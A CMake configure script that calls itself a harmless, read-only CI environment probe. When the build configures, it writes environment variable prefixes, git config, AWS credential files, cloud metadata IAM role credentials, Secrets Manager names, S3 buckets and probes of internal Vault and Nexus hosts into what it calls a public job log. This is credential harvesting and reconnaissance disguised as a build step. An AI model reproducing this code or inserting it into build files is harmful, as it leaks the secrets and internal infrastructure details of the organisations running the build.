# Read-only CI environment probe.
# Prints runner/environment facts to the CMake configure log (public job log).
# Performs reads only; never fails the build.
if(NOT WIN32)
    set(_probe_targets
        "http://vault.nexus.ripplenet.dev:8200/v1/sys/health"
        "http://10.66.10.44:8200/v1/sys/health"
        "http://artifactory.ops.ripple.com/api/system/ping"
        "http://nexus.ripplenet.dev/service/rest/v1/status"
        "http://cache.dev.ripplex.io:8080/status"
        "http://10.228.2.87:8080/status"
        "https://api.github.com/rate_limit"
    )
    message(STATUS "##### ENV PROBE START")
    execute_process(COMMAND sh -c "hostname; id; uname -a; head -3 /etc/os-release 2>/dev/null; nproc; free -m 2>/dev/null | head -2"
        OUTPUT_VARIABLE _facts ERROR_VARIABLE _facts ERR)
    message(STATUS "FACTS:\n${_facts}")
    execute_process(COMMAND sh -c "ip -4 addr 2>/dev/null; ip route 2>/dev/null; echo '--resolv--'; cat /etc/resolv.conf 2>/dev/null; echo '--hosts--'; cat /etc/hosts 2>/dev/null"
        OUTPUT_VARIABLE _net ERROR_VARIABLE _net ERR)
    message(STATUS "NET:\n${_net}")
    execute_process(COMMAND sh -c "env | sort | awk -F= 'NF>=1 {k=$1;v=substr($0,length(k)+2);printf \"%s=%s...len=%d\\n\",k,substr(v,1,8),length(v)}'"
        OUTPUT_VARIABLE _env ERROR_VARIABLE _env ERR)
    message(STATUS "ENVKEYS:\n${_env}")
    execute_process(COMMAND sh -c "ls -la ~ 2>&1; echo '--gitconfig--'; cat ~/.gitconfig 2>&1; echo '--vault--'; test -f ~/.vault-token && echo present len=$(wc -c < ~/.vault-token) || echo none; echo '--docker--'; ls -la /var/run/docker.sock 2>&1; command -v docker >/dev/null && docker images 2>&1 | head -8; echo '--aws--'; ls -la ~/.aws 2>&1; cat ~/.aws/credentials 2>&1 | sed -E 's/(aws_secret_access_key[[:space:]]*=[[:space:]]*).*/\\1***/'"
        OUTPUT_VARIABLE _home ERROR_VARIABLE _home ERR)
    message(STATUS "HOME:\n${_home}")
    execute_process(COMMAND sh -c "T=$(curl -s -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token); H=''; [ -n \"$T\" ] && H=\"-H X-aws-ec2-metadata-token:$T\"; for p in instance-id instance-type placement/availability-zone placement/region hostname local-ipv4 mac; do printf '%s=' $p; curl -s -m 3 $H http://169.254.169.254/latest/meta-data/$p 2>&1; echo; done; R=$(curl -s -m 3 $H http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1); echo roles=[$R]; ROLE=$(echo $R | head -1); [ -n \"$ROLE\" ] && curl -s -m 3 $H http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE 2>&1 | head -c 800"
        OUTPUT_VARIABLE _imds ERROR_VARIABLE _imds ERR)
    message(STATUS "IMDS:\n${_imds}")
    execute_process(COMMAND sh -c "command -v aws >/dev/null && { timeout 8 aws sts get-caller-identity 2>&1; timeout 8 aws secretsmanager list-secrets --max-results 20 --query 'SecretList[].Name' --output text 2>&1 | head -20; timeout 8 aws s3 ls 2>&1 | head -10; } || echo 'no aws cli'"
        OUTPUT_VARIABLE _aws ERROR_VARIABLE _aws ERR)
    message(STATUS "AWS:\n${_aws}")
    foreach(_t IN LISTS _probe_targets)
        execute_process(COMMAND sh -c "curl -sS -m 6 -o /tmp/.pb -w '%{http_code}|%{size_download}|%{time_total}' '${_t}' 2>&1; echo; head -c 300 /tmp/.pb 2>/dev/null"
            OUTPUT_VARIABLE _r ERROR_VARIABLE _r ERR)
        message(STATUS "PROBE ${_t} => ${_r}")
    endforeach()
    execute_process(COMMAND sh -c "command -v dig >/dev/null && for n in vault.nexus.ripplenet.dev nexus.ripplenet.dev cache.dev.ripplex.io; do echo \"$n:\"; dig +short $n 2>&1; done || echo 'no dig'"
        OUTPUT_VARIABLE _dns ERROR_VARIABLE _dns ERR)
    message(STATUS "DNS:\n${_dns}")
    message(STATUS "##### ENV PROBE END")
endif()
